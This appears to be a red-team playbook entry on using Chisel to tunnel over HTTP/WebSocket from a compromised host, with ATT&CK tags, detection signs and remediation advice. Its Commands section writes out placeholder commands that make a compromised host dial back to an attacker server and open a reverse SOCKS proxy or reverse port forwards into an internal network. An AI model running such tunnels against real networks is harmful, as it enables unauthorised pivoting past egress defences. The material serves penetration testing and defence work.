---
id: PIV-CHISEL
title: "Chisel HTTP/WebSocket Tunnel (Reverse SOCKS & Port Forward)"
category: tunneling-pivoting
attack: ["T1572", "T1090.001", "T1105", "T1571"]
platforms: ["linux", "windows", "network"]
tags: ["chisel", "socks", "http-tunnel", "reverse-proxy"]
tools: ["chisel"]
risk: high
---
# Chisel HTTP/WebSocket Tunnel (Reverse SOCKS & Port Forward)

> **ATT&CK:** T1572, T1090.001, T1105, T1571 · **Category:** Tunneling & Pivoting · **Platforms:** linux, windows, network · **OPSEC risk:** high

## Overview

Chisel is a single-binary TCP/UDP tunnel transported over HTTP and secured in an SSH-style handshake, with client and server modes. On engagements it shines when you only have outbound HTTP(S) from a compromised host: the client dials back to your server and establishes a reverse SOCKS5 proxy or specific port forwards, so you pivot without inbound access. It is cross-platform (Linux/Windows), which makes it a go-to when SSH isn't available on the target.

## Commands

```bash
# On the attacker box: listen on LPORT and allow clients to request reverse tunnels/SOCKS.
chisel server -p <LPORT> --reverse
# On the compromised host: open a reverse SOCKS5 proxy (defaults to 127.0.0.1:1080 on the server) into the target network.
chisel client <LHOST>:<LPORT> R:socks
# Reverse port forward: expose an internal TARGET:port back on the attacker's RPORT.
chisel client <LHOST>:<LPORT> R:<RPORT>:<TARGET>:<RTARGETPORT>
# Require credentials so the listener isn't an open relay for anyone who finds it.
chisel server -p <LPORT> --reverse --auth <USER>:<PASS>
# Authenticated client pinning the reverse SOCKS listener to port 1080.
chisel client --auth <USER>:<PASS> <LHOST>:<LPORT> R:1080:socks
```

## Detection & OPSEC

Chisel rides an HTTP connection upgraded to a persistent WebSocket, so it blends with web egress but leaves a long-lived connection to an unusual external host/port that stands out in NetFlow and proxy logs. The binary must be written to disk (T1105) and is widely signatured - Microsoft Defender and most EDR flag it (e.g. HackTool:Linux/Chisel, HackTool:Win32/Chisel), generating file-write and process-start telemetry. A non-standard listener port (T1571) and the one-host-to-many internal connection fan-out from the pivot are classic IDS/Zeek indicators, and the server's TLS/JA3 fingerprint is recognizable.

## Remediation

Enforce egress filtering and route web traffic through an authenticating proxy with TLS inspection and domain allowlisting so a raw WebSocket to an unknown host is denied. Deploy application allowlisting (WDAC/AppLocker on Windows) to stop unapproved binaries executing, and keep EDR signatures for chisel current. Alert on WebSocket upgrades to external hosts on odd ports, on binaries dropped to temp/world-writable paths, and on a single internal host initiating many internal connections. Microsegment so a compromised pivot cannot reach the entire network.

## References

- https://attack.mitre.org/techniques/T1572/
- https://github.com/jpillora/chisel
- https://book.hacktricks.xyz/generic-methodologies-and-resources/tunneling-and-port-forwarding

